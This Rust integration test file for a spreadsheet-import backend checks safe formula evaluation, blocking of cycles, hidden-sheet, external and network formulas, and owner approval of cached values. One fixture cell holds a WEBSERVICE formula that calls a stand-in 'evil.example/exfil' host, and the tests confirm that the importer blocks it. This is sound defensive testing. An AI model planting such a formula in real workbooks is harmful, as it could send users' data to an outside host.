use std::collections::HashMap;
use std::io::{Cursor, Write};
use std::path::PathBuf;
use std::sync::Arc;

use axum::body::Body;
use http::{Request, StatusCode};
use http_body_util::BodyExt;
use serde_json::Value;
use tokio_util::sync::CancellationToken;
use tower::ServiceExt;
use zeo_backend::auth::{CSRF_HEADER_NAME, IDEMPOTENCY_KEY_HEADER};
use zeo_backend::ingestion_worker::{WorkerStepResult, process_next_job};
use zeo_backend::repositories::auth_repo;
use zeo_backend::{
    AppConfig, AppState, BlobStore, Database, DatabaseStatus, Embedder, LocalBlobStore,
    UnconfiguredEmbedder, UnconfiguredKnowledgeStore, build_router, issue_session,
};
use zeo_engine::UnavailableEngine;
use zeo_engine::analytics::compiler::compile_plan;
use zeo_engine::analytics::importer::import_workbook_xlsx;
use zeo_engine::analytics::{
    AnalyticsError, AnalyticsLimits, AnalyticsPlan, FormulaColumnStatus, FormulaEvalStatus,
    MeasureOp, MeasureSpec, SnapshotCell,
};
use zeo_engine::ingestion::IngestionLimits;
use zeo_security::OwnerId;
use zip::write::SimpleFileOptions;

struct TempDirGuard {
    path: PathBuf,
}

impl TempDirGuard {
    fn new(prefix: &str) -> Self {
        let path = std::env::temp_dir().join(format!("{prefix}-{}", OwnerId::generate()));
        let _ = std::fs::create_dir_all(&path);
        Self { path }
    }

    fn sqlite_url(&self) -> String {
        let p = self.path.join("zeo.db");
        format!("sqlite://{}", p.to_string_lossy().replace('\\', "/"))
    }

    fn blob_dir(&self) -> PathBuf {
        self.path.join("blobs")
    }
}

impl Drop for TempDirGuard {
    fn drop(&mut self) {
        let _ = std::fs::remove_dir_all(&self.path);
    }
}

fn config_with(pairs: &[(&str, &str)]) -> Result<AppConfig, zeo_backend::ConfigError> {
    let mut map: HashMap<String, String> = pairs
        .iter()
        .map(|(k, v)| ((*k).to_owned(), (*v).to_owned()))
        .collect();
    map.entry("ZEO_ALLOWED_OWNER_SUBJECT".to_owned())
        .or_insert_with(|| "test|owner".to_owned());
    AppConfig::from_lookup(|key| map.get(key).cloned())
}

async fn read_json(resp: axum::response::Response) -> Result<Value, Box<dyn std::error::Error>> {
    let bytes = resp.into_body().collect().await?.to_bytes();
    Ok(serde_json::from_slice(&bytes)?)
}

fn multipart_body(boundary: &str, filename: &str, bytes: &[u8]) -> Vec<u8> {
    let mut body = Vec::new();
    body.extend_from_slice(format!("--{boundary}\r\n").as_bytes());
    body.extend_from_slice(
        format!(
            "Content-Disposition: form-data; name=\"file\"; filename=\"{filename}\"\r\nContent-Type: application/octet-stream\r\n\r\n"
        )
        .as_bytes(),
    );
    body.extend_from_slice(bytes);
    body.extend_from_slice(format!("\r\n--{boundary}--\r\n").as_bytes());
    body
}

struct SheetPart<'a> {
    name: &'a str,
    hidden: bool,
    xml: String,
}

fn build_xlsx(sheets: &[SheetPart<'_>]) -> Result<Vec<u8>, Box<dyn std::error::Error>> {
    let mut wb_sheets = String::new();
    let mut rels = String::new();
    let mut cts = String::new();
    for (idx, s) in sheets.iter().enumerate() {
        let n = idx + 1;
        let state = if s.hidden { r#" state="hidden""# } else { "" };
        wb_sheets.push_str(&format!(
            r#"<sheet name="{}" sheetId="{n}"{state} r:id="rId{n}"/>"#,
            s.name
        ));
        rels.push_str(&format!(
            r#"<Relationship Id="rId{n}" Type="http://schemas.openxmlformats.org/officeDocument/2006/relationships/worksheet" Target="worksheets/sheet{n}.xml"/>"#
        ));
        cts.push_str(&format!(
            r#"<Override PartName="/xl/worksheets/sheet{n}.xml" ContentType="application/vnd.openxmlformats-officedocument.spreadsheetml.worksheet+xml"/>"#
        ));
    }
    let wb_xml = format!(
        r#"<?xml version="1.0" encoding="UTF-8"?>
<workbook xmlns="http://schemas.openxmlformats.org/spreadsheetml/2006/main"
          xmlns:r="http://schemas.openxmlformats.org/officeDocument/2006/relationships">
  <sheets>{wb_sheets}</sheets>
</workbook>"#
    );
    let wb_rels = format!(
        r#"<?xml version="1.0" encoding="UTF-8"?>
<Relationships xmlns="http://schemas.openxmlformats.org/package/2006/relationships">{rels}</Relationships>"#
    );
    let root_rels = r#"<?xml version="1.0" encoding="UTF-8"?>
<Relationships xmlns="http://schemas.openxmlformats.org/package/2006/relationships">
  <Relationship Id="rId1" Type="http://schemas.openxmlformats.org/officeDocument/2006/relationships/officeDocument" Target="xl/workbook.xml"/>
</Relationships>"#;
    let content_types = format!(
        r#"<?xml version="1.0" encoding="UTF-8"?>
<Types xmlns="http://schemas.openxmlformats.org/package/2006/content-types">
  <Default Extension="rels" ContentType="application/vnd.openxmlformats-package.relationships+xml"/>
  <Default Extension="xml" ContentType="application/xml"/>
  <Override PartName="/xl/workbook.xml" ContentType="application/vnd.openxmlformats-officedocument.spreadsheetml.sheet.main+xml"/>
  {cts}
</Types>"#
    );

    let mut cursor = Cursor::new(Vec::new());
    {
        let mut zip = zip::ZipWriter::new(&mut cursor);
        let opts = SimpleFileOptions::default();
        zip.start_file("[Content_Types].xml", opts)?;
        zip.write_all(content_types.as_bytes())?;
        zip.start_file("_rels/.rels", opts)?;
        zip.write_all(root_rels.as_bytes())?;
        zip.start_file("xl/workbook.xml", opts)?;
        zip.write_all(wb_xml.as_bytes())?;
        zip.start_file("xl/_rels/workbook.xml.rels", opts)?;
        zip.write_all(wb_rels.as_bytes())?;
        for (idx, s) in sheets.iter().enumerate() {
            zip.start_file(format!("xl/worksheets/sheet{}.xml", idx + 1), opts)?;
            zip.write_all(s.xml.as_bytes())?;
        }
        zip.finish()?;
    }
    Ok(cursor.into_inner())
}

#[test]
fn safe_formula_subset_cross_sheet_lookups_dates_and_financial_functions_evaluate()
-> Result<(), Box<dyn std::error::Error>> {
    // Sheet 1: Data (A=Item, B=Region, C=Amount, D=Date, E=CashFlow)
    let data_xml = r#"<?xml version="1.0" encoding="UTF-8"?>
<worksheet xmlns="http://schemas.openxmlformats.org/spreadsheetml/2006/main">
  <sheetData>
    <row r="1">
      <c r="A1" t="inlineStr"><is><t>Item</t></is></c>
      <c r="B1" t="inlineStr"><is><t>Region</t></is></c>
      <c r="C1" t="inlineStr"><is><t>Amount</t></is></c>
      <c r="D1" t="inlineStr"><is><t>Date</t></is></c>
      <c r="E1" t="inlineStr"><is><t>CashFlow</t></is></c>
    </row>
    <row r="2">
      <c r="A2" t="inlineStr"><is><t>Alpha</t></is></c>
      <c r="B2" t="inlineStr"><is><t>East</t></is></c>
      <c r="C2"><v>100</v></c>
      <c r="D2" t="inlineStr"><is><t>2026-02-15</t></is></c>
      <c r="E2"><v>-1000</v></c>
    </row>
    <row r="3">
      <c r="A3" t="inlineStr"><is><t>Beta</t></is></c>
      <c r="B3" t="inlineStr"><is><t>West</t></is></c>
      <c r="C3"><v>250</v></c>
      <c r="D3" t="inlineStr"><is><t>2026-06-10</t></is></c>
      <c r="E3"><v>1100</v></c>
    </row>
    <row r="4">
      <c r="A4" t="inlineStr"><is><t>Gamma</t></is></c>
      <c r="B4" t="inlineStr"><is><t>East</t></is></c>
      <c r="C4"><v>150</v></c>
      <c r="D4" t="inlineStr"><is><t>2026-09-01</t></is></c>
      <c r="E4"><v>0</v></c>
    </row>
  </sheetData>
</worksheet>"#;

    // Sheet 2: Calc — exercises arithmetic, ^, %, SUM/AVERAGE/MIN/MAX/COUNT/COUNTA,
    // IF/IFERROR/AND/OR/NOT, SUMIF/SUMIFS/COUNTIF/COUNTIFS/AVERAGEIF,
    // exact VLOOKUP/XLOOKUP/INDEX/MATCH, ROUND/ROUNDUP/ROUNDDOWN/ABS,
    // YEAR/MONTH/DAY/DATE/EOMONTH, NPV/IRR/PV/FV/PMT, and cross-sheet refs!
    let calc_xml = r#"<?xml version="1.0" encoding="UTF-8"?>
<worksheet xmlns="http://schemas.openxmlformats.org/spreadsheetml/2006/main">
  <sheetData>
    <row r="1">
      <c r="A1" t="inlineStr"><is><t>Metric</t></is></c>
      <c r="B1" t="inlineStr"><is><t>Val</t></is></c>
    </row>
    <row r="2"><c r="A2" t="inlineStr"><is><t>arith</t></is></c><c r="B2"><f>(2^3 + 2) * 50%</f><v>999</v></c></row>
    <row r="3"><c r="A3" t="inlineStr"><is><t>sum</t></is></c><c r="B3"><f>SUM(Data!$C$2:$C$4)</f><v>500</v></c></row>
    <row r="4"><c r="A4" t="inlineStr"><is><t>sumif</t></is></c><c r="B4"><f>SUMIF(Data!B2:B4,"East",Data!C2:C4)</f><v>250</v></c></row>
    <row r="5"><c r="A5" t="inlineStr"><is><t>sumifs</t></is></c><c r="B5"><f>SUMIFS(Data!C2:C4,Data!B2:B4,"East",Data!C2:C4,"&gt;120")</f><v>150</v></c></row>
    <row r="6"><c r="A6" t="inlineStr"><is><t>countif</t></is></c><c r="B6"><f>COUNTIF(Data!B2:B4,"East")</f><v>2</v></c></row>
    <row r="7"><c r="A7" t="inlineStr"><is><t>avgif</t></is></c><c r="B7"><f>AVERAGEIF(Data!B2:B4,"East",Data!C2:C4)</f><v>125</v></c></row>
    <row r="8"><c r="A8" t="inlineStr"><is><t>vlookup</t></is></c><c r="B8"><f>VLOOKUP("Beta",Data!A2:C4,3,FALSE)</f><v>250</v></c></row>
    <row r="9"><c r="A9" t="inlineStr"><is><t>xlookup</t></is></c><c r="B9"><f>XLOOKUP("Gamma",Data!A2:A4,Data!C2:C4,0,0)</f><v>150</v></c></row>
    <row r="10"><c r="A10" t="inlineStr"><is><t>idxmatch</t></is></c><c r="B10"><f>INDEX(Data!C2:C4,MATCH("Alpha",Data!A2:A4,0))</f><v>100</v></c></row>
    <row r="11"><c r="A11" t="inlineStr"><is><t>iferror</t></is></c><c r="B11"><f>IFERROR(10/0, IF(AND(OR(TRUE,FALSE),NOT(FALSE)), ABS(-42), 0))</f><v>42</v></c></row>
    <row r="12"><c r="A12" t="inlineStr"><is><t>round</t></is></c><c r="B12"><f>ROUND(1.25,1) + ROUNDUP(1.21,1) + ROUNDDOWN(1.29,1)</f><v>3.8</v></c></row>
    <row r="13"><c r="A13" t="inlineStr"><is><t>datepart</t></is></c><c r="B13"><f>YEAR(Data!D2) + MONTH(Data!D2) + DAY(EOMONTH(DATE(2026,2,1),0))</f><v>2056</v></c></row>
    <row r="14"><c r="A14" t="inlineStr"><is><t>irr</t></is></c><c r="B14"><f>ROUND(IRR(Data!E2:E3)*100, 2)</f><v>10</v></c></row>
    <row r="15"><c r="A15" t="inlineStr"><is><t>npv</t></is></c><c r="B15"><f>ROUND(NPV(10%, 110), 2)</f><v>100</v></c></row>
    <row r="16"><c r="A16" t="inlineStr"><is><t>chained</t></is></c><c r="B16"><f>B3 + B4</f><v>750</v></c></row>
  </sheetData>
</worksheet>"#;

    let xlsx = build_xlsx(&[
        SheetPart {
            name: "Data",
            hidden: false,
            xml: data_xml.to_owned(),
        },
        SheetPart {
            name: "Calc",
            hidden: false,
            xml: calc_xml.to_owned(),
        },
    ])?;

    let wb = import_workbook_xlsx(&xlsx, &AnalyticsLimits::default())?;
    let calc = &wb.sheets[1];

    // All formulas in Calc!B evaluated in the safe subset -> Verified!
    assert_eq!(
        calc.schema.columns[1].formula_status,
        FormulaColumnStatus::Verified
    );
    assert_eq!(calc.schema.formula_cell_count, 15);
    // Row 2 cached 999 vs recalculated 5 -> 1 cache discrepancy flagged and recalculated preferred!
    assert_eq!(calc.schema.formula_discrepancy_count, 1);
    assert!(
        calc.warnings
            .iter()
            .any(|w| w == "FORMULA_CACHE_MISMATCH:c2")
    );
    assert!(
        wb.warnings
            .iter()
            .any(|w| w == "FORMULA_CACHE_DISCREPANCY_DETECTED")
    );

    let vals: Vec<f64> = calc
        .rows
        .iter()
        .map(|(_, cells)| match &cells[1] {
            SnapshotCell::Decimal(f) => *f,
            SnapshotCell::Integer(i) => *i as f64,
            other => panic!("expected numeric cell, got {other:?}"),
        })
        .collect();
    let expected = [
        5.0, 500.0, 250.0, 150.0, 2.0, 125.0, 250.0, 150.0, 100.0, 42.0, 3.8, 2056.0, 10.0, 100.0,
        750.0,
    ];
    for (i, (got, exp)) in vals.iter().zip(expected.iter()).enumerate() {
        assert!(
            (got - exp).abs() < 1e-6,
            "row {} mismatch: got {got}, expected {exp}",
            i + 2
        );
    }

    Ok(())
}

#[test]
fn blocked_formulas_cycles_hidden_external_forbidden_and_missing_cache_cannot_bypass()
-> Result<(), Box<dyn std::error::Error>> {
    let sheet_xml = r#"<?xml version="1.0" encoding="UTF-8"?>
<worksheet xmlns="http://schemas.openxmlformats.org/spreadsheetml/2006/main">
  <sheetData>
    <row r="1">
      <c r="A1" t="inlineStr"><is><t>CycleA</t></is></c>
      <c r="B1" t="inlineStr"><is><t>CycleB</t></is></c>
      <c r="C1" t="inlineStr"><is><t>HiddenDep</t></is></c>
      <c r="D1" t="inlineStr"><is><t>ExternalRef</t></is></c>
      <c r="E1" t="inlineStr"><is><t>NetworkFn</t></is></c>
      <c r="F1" t="inlineStr"><is><t>NoCacheFn</t></is></c>
    </row>
    <row r="2">
      <c r="A2"><f>B2+1</f><v>10</v></c>
      <c r="B2"><f>A2+1</f><v>11</v></c>
      <c r="C2"><f>SecretSheet!A2</f><v>50</v></c>
      <c r="D2"><f>[External.xlsx]Sheet1!A1</f><v>20</v></c>
      <c r="E2"><f>WEBSERVICE("https://evil.example/exfil")</f><v>1</v></c>
      <c r="F2"><f>SQRT(16)</f></c>
    </row>
  </sheetData>
</worksheet>"#;

    let hidden_xml = r#"<?xml version="1.0" encoding="UTF-8"?>
<worksheet xmlns="http://schemas.openxmlformats.org/spreadsheetml/2006/main">
  <sheetData>
    <row r="1"><c r="A1" t="inlineStr"><is><t>HiddenVal</t></is></c></row>
    <row r="2"><c r="A2"><v>50</v></c></row>
  </sheetData>
</worksheet>"#;

    let xlsx = build_xlsx(&[
        SheetPart {
            name: "Main",
            hidden: false,
            xml: sheet_xml.to_owned(),
        },
        SheetPart {
            name: "SecretSheet",
            hidden: true,
            xml: hidden_xml.to_owned(),
        },
    ])?;

    let wb = import_workbook_xlsx(&xlsx, &AnalyticsLimits::default())?;
    let main_sheet = &wb.sheets[0];
    assert!(wb.warnings.iter().any(|w| w == "FORMULA_CYCLE_DETECTED"));
    assert!(!wb.formula_graph.cycles.is_empty());

    // Every single blocked column MUST be marked Blocked and refused EVEN WITH allow_cached_formulas=true!
    let expected_statuses = [
        (
            "c1",
            FormulaEvalStatus::BlockedCycle,
            "FORMULA_BLOCKED_CYCLE:c1",
        ),
        (
            "c2",
            FormulaEvalStatus::BlockedCycle,
            "FORMULA_BLOCKED_CYCLE:c2",
        ),
        (
            "c3",
            FormulaEvalStatus::BlockedHiddenDependency,
            "FORMULA_BLOCKED_HIDDEN_DEPENDENCY:c3",
        ),
        (
            "c4",
            FormulaEvalStatus::BlockedExternalReference,
            "FORMULA_BLOCKED_EXTERNAL_REF:c4",
        ),
        (
            "c5",
            FormulaEvalStatus::BlockedForbiddenFunction,
            "FORMULA_BLOCKED_FORBIDDEN_FUNCTION:c5",
        ),
        (
            "c6",
            FormulaEvalStatus::BlockedMissingCache,
            "FORMULA_BLOCKED_MISSING_CACHE:c6",
        ),
    ];

    for (idx, (col_id, eval_st, warn)) in expected_statuses.iter().enumerate() {
        assert_eq!(
            main_sheet.schema.columns[idx].formula_status,
            FormulaColumnStatus::Blocked,
            "column {col_id} must be Blocked"
        );
        assert!(
            main_sheet.warnings.iter().any(|w| w == warn),
            "missing warning {warn} in {:?}",
            main_sheet.warnings
        );
        assert!(
            wb.formula_records
                .iter()
                .any(|r| r.column_id.as_deref() == Some(*col_id) && r.status == *eval_st),
            "missing formula_record status {eval_st:?} for {col_id}"
        );

        let plan = AnalyticsPlan {
            dataset_id: "ds_blocked".to_owned(),
            revision: 1,
            sheet_id: "s1".to_owned(),
            dimensions: vec![],
            measures: vec![MeasureSpec {
                column: Some((*col_id).to_owned()),
                op: MeasureOp::NonNullCount,
                alias: "cnt".to_owned(),
                filter: None,
            }],
            derived_metrics: vec![],
            filters: vec![],
            filter_expr: None,
            having: vec![],
            order: vec![],
            limit: 10,
            // Even with allow_cached_formulas = true, blocked columns MUST fail!
            allow_cached_formulas: true,
        };
        assert!(matches!(
            compile_plan(&plan, &main_sheet.schema, &AnalyticsLimits::default()),
            Err(AnalyticsError::UnsupportedFormula { .. })
        ));
    }

    Ok(())
}

#[tokio::test]
async fn formula_cache_consent_approval_binding_and_discrepancy_sse_flow()
-> Result<(), Box<dyn std::error::Error>> {
    let tmp = TempDirGuard::new("zeo-formula-consent");
    let db = Database::connect(&tmp.sqlite_url(), 3, 5_000).await?;
    db.migrate().await?;

    let blobs = Arc::new(LocalBlobStore::open(tmp.blob_dir())?);
    let alice = auth_repo::upsert_owner(db.pool(), "oidc|alice", "Alice").await?;
    let bob = auth_repo::upsert_owner(db.pool(), "oidc|bob", "Bob").await?;
    let sess_a = issue_session(&db, alice, 3600)
        .await
        .map_err(|e| e.to_string())?;
    let sess_b = issue_session(&db, bob, 3600)
        .await
        .map_err(|e| e.to_string())?;
    let cookie_a = format!("zeo_session={}", sess_a.raw_session_token);
    let cookie_b = format!("zeo_session={}", sess_b.raw_session_token);

    let cfg = Arc::new(config_with(&[("ZEO_ENV", "test")])?);
    let app = build_router(
        AppState::new(
            cfg,
            Arc::new(UnavailableEngine::default()),
            DatabaseStatus::Ready,
            CancellationToken::new(),
        )
        .with_database(db.clone())
        .with_blob_store(Arc::clone(&blobs) as Arc<dyn BlobStore>),
    );

    // c1=Date, c2=RevenuePaise (recalculated with stale cache 999999 vs 120000!),
    // c3=EligibleCached (SQRT with cached 400 -> requires approval!),
    // c4=BlockedCol (WEBSERVICE -> never approvable!).
    let xml = r#"<?xml version="1.0" encoding="UTF-8"?>
<worksheet xmlns="http://schemas.openxmlformats.org/spreadsheetml/2006/main">
  <sheetData>
    <row r="1">
      <c r="A1" t="inlineStr"><is><t>Date</t></is></c>
      <c r="B1" t="inlineStr"><is><t>RevenuePaise</t></is></c>
      <c r="C1" t="inlineStr"><is><t>EligibleCached</t></is></c>
      <c r="D1" t="inlineStr"><is><t>BlockedCol</t></is></c>
    </row>
    <row r="2">
      <c r="A2" t="inlineStr"><is><t>2026-01-10</t></is></c>
      <c r="B2"><v>80000</v></c>
      <c r="C2"><f>SQRT(B2)</f><v>400</v></c>
      <c r="D2"><f>WEBSERVICE("https://example.com")</f><v>1</v></c>
    </row>
    <row r="3">
      <c r="A3" t="inlineStr"><is><t>2026-02-15</t></is></c>
      <c r="B3"><f>B2 + 40000</f><v>999999</v></c>
      <c r="C3"><v>100</v></c>
      <c r="D3"><v>2</v></c>
    </row>
  </sheetData>
</worksheet>"#;

    let xlsx = build_xlsx(&[SheetPart {
        name: "Sales",
        hidden: false,
        xml: xml.to_owned(),
    }])?;

    let boundary = "formulaboundary";
    let up = app
        .clone()
        .oneshot(
            Request::builder()
                .method("POST")
                .uri("/api/v1/documents")
                .header("cookie", &cookie_a)
                .header(CSRF_HEADER_NAME, &sess_a.csrf_token)
                .header(IDEMPOTENCY_KEY_HEADER, "idem-formula-001")
                .header(
                    "content-type",
                    format!("multipart/form-data; boundary={boundary}"),
                )
                .body(Body::from(multipart_body(boundary, "Formulas.xlsx", &xlsx)))?,
        )
        .await?;
    assert_eq!(up.status(), StatusCode::ACCEPTED);
    let doc_id = read_json(up).await?["document_id"]
        .as_str()
        .ok_or("missing doc_id")?
        .to_owned();

    let step = process_next_job(
        &db,
        Arc::clone(&blobs) as Arc<dyn BlobStore>,
        Arc::new(UnconfiguredKnowledgeStore),
        Arc::new(UnconfiguredEmbedder::default()) as Arc<dyn Embedder>,
        &IngestionLimits::default(),
    )
    .await?;
    assert!(matches!(step, WorkerStepResult::Published { .. }));

    // Confirm private formula_cells records persisted in SQLite!
    let fc_count: i64 = sqlx::query_scalar("SELECT COUNT(*) FROM formula_cells WHERE owner_id = ?")
        .bind(alice.to_string())
        .fetch_one(db.pool())
        .await?;
    assert_eq!(fc_count, 3);

    let schema_resp = app
        .clone()
        .oneshot(
            Request::builder()
                .uri(format!("/api/v1/documents/{doc_id}/schema"))
                .header("cookie", &cookie_a)
                .body(Body::empty())?,
        )
        .await?;
    let ds_id = read_json(schema_resp).await?["sheets"][0]["dataset_id"]
        .as_str()
        .ok_or("missing dataset_id")?
        .to_owned();

    // 1. Chat on verified recalculated column B prefers recalculated 120000 (total 200000, NOT 1079999!)
    //    and streams a `formula.warning` frame flagging the discrepancy.
    let cv =
        zeo_backend::repositories::conversations_repo::create_conversation(db.pool(), alice, None)
            .await?;
    let chat_resp = app
        .clone()
        .oneshot(
            Request::builder()
                .method("POST")
                .uri("/api/v1/chat")
                .header("cookie", &cookie_a)
                .header(CSRF_HEADER_NAME, &sess_a.csrf_token)
                .header(IDEMPOTENCY_KEY_HEADER, "idem-fchat-001")
                .header("content-type", "application/json")
                .body(Body::from(
                    serde_json::json!({
                        "conversation_id": cv.id,
                        "source_ids": [doc_id],
                        "mode": "analytics",
                        "message": "Sum revenue for 2026",
                        "output": ["text", "table"]
                    })
                    .to_string(),
                ))?,
        )
        .await?;
    assert_eq!(chat_resp.status(), StatusCode::OK);
    let raw = String::from_utf8(chat_resp.into_body().collect().await?.to_bytes().to_vec())?;
    let evs: Vec<Value> = raw
        .lines()
        .filter_map(|l| l.strip_prefix("data:"))
        .map(serde_json::from_str::<Value>)
        .collect::<Result<_, _>>()?;
    let fw = evs
        .iter()
        .find(|e| e["type"] == "formula.warning")
        .ok_or("expected formula.warning frame")?;
    assert_eq!(fw["discrepancy_count"], 1);
    assert_eq!(fw["requires_consent"], true);
    assert_eq!(fw["blocked"], true);
    let table = evs
        .iter()
        .find(|e| e["type"] == "table")
        .ok_or("expected table frame")?;
    assert_eq!(table["totalMinorUnits"], 200_000);

    // 2. Unsupported eligible cached column c3 refused without consent EVEN IF allow_cached_formulas=true!
    let cached_plan = AnalyticsPlan {
        dataset_id: ds_id.clone(),
        revision: 1,
        sheet_id: "s1".to_owned(),
        dimensions: vec![],
        measures: vec![MeasureSpec {
            column: Some("c3".to_owned()),
            op: MeasureOp::Sum,
            alias: "total".to_owned(),
            filter: None,
        }],
        derived_metrics: vec![],
        filters: vec![],
        filter_expr: None,
        having: vec![],
        order: vec![],
        limit: 10,
        allow_cached_formulas: true,
    };
    let unapproved = app
        .clone()
        .oneshot(
            Request::builder()
                .method("POST")
                .uri("/api/v1/analytics/query")
                .header("cookie", &cookie_a)
                .header(CSRF_HEADER_NAME, &sess_a.csrf_token)
                .header("content-type", "application/json")
                .body(Body::from(serde_json::to_string(&cached_plan)?))?,
        )
        .await?;
    assert_eq!(unapproved.status(), StatusCode::BAD_REQUEST);

    // Wrong owner cannot approve -> 404.
    let bob_approve = app
        .clone()
        .oneshot(
            Request::builder()
                .method("POST")
                .uri("/api/v1/analytics/approvals")
                .header("cookie", &cookie_b)
                .header(CSRF_HEADER_NAME, &sess_b.csrf_token)
                .header("content-type", "application/json")
                .body(Body::from(
                    serde_json::json!({
                        "plan": cached_plan,
                        "confirm_cached_formulas": true
                    })
                    .to_string(),
                ))?,
        )
        .await?;
    assert_eq!(bob_approve.status(), StatusCode::NOT_FOUND);

    // Blocked column c4 CANNOT be approved -> 400.
    let mut blocked_plan = cached_plan.clone();
    blocked_plan.measures[0].column = Some("c4".to_owned());
    let blocked_approve = app
        .clone()
        .oneshot(
            Request::builder()
                .method("POST")
                .uri("/api/v1/analytics/approvals")
                .header("cookie", &cookie_a)
                .header(CSRF_HEADER_NAME, &sess_a.csrf_token)
                .header("content-type", "application/json")
                .body(Body::from(
                    serde_json::json!({
                        "plan": blocked_plan,
                        "confirm_cached_formulas": true
                    })
                    .to_string(),
                ))?,
        )
        .await?;
    assert_eq!(blocked_approve.status(), StatusCode::BAD_REQUEST);

    // Owner A approves the exact plan on revision 1 -> 200.
    let approve = app
        .clone()
        .oneshot(
            Request::builder()
                .method("POST")
                .uri("/api/v1/analytics/approvals")
                .header("cookie", &cookie_a)
                .header(CSRF_HEADER_NAME, &sess_a.csrf_token)
                .header("content-type", "application/json")
                .body(Body::from(
                    serde_json::json!({
                        "plan": cached_plan,
                        "confirm_cached_formulas": true
                    })
                    .to_string(),
                ))?,
        )
        .await?;
    assert_eq!(approve.status(), StatusCode::OK);
    let ap_json = read_json(approve).await?;
    assert_eq!(ap_json["approved_columns"], serde_json::json!(["c3"]));

    // Now the exact approved plan executes cleanly using cached 400 + 100 = 500!
    let approved_q = app
        .clone()
        .oneshot(
            Request::builder()
                .method("POST")
                .uri("/api/v1/analytics/query")
                .header("cookie", &cookie_a)
                .header(CSRF_HEADER_NAME, &sess_a.csrf_token)
                .header("content-type", "application/json")
                .body(Body::from(serde_json::to_string(&cached_plan)?))?,
        )
        .await?;
    assert_eq!(approved_q.status(), StatusCode::OK);
    assert_eq!(read_json(approved_q).await?["rows"][0]["total"], 500);

    // Mutating ANY part of the plan (e.g. limit=20) invalidates plan_hash binding -> 400!
    let mut mutated = cached_plan;
    mutated.limit = 20;
    let mutated_q = app
        .oneshot(
            Request::builder()
                .method("POST")
                .uri("/api/v1/analytics/query")
                .header("cookie", &cookie_a)
                .header(CSRF_HEADER_NAME, &sess_a.csrf_token)
                .header("content-type", "application/json")
                .body(Body::from(serde_json::to_string(&mutated)?))?,
        )
        .await?;
    assert_eq!(mutated_q.status(), StatusCode::BAD_REQUEST);

    db.close().await;
    Ok(())
}
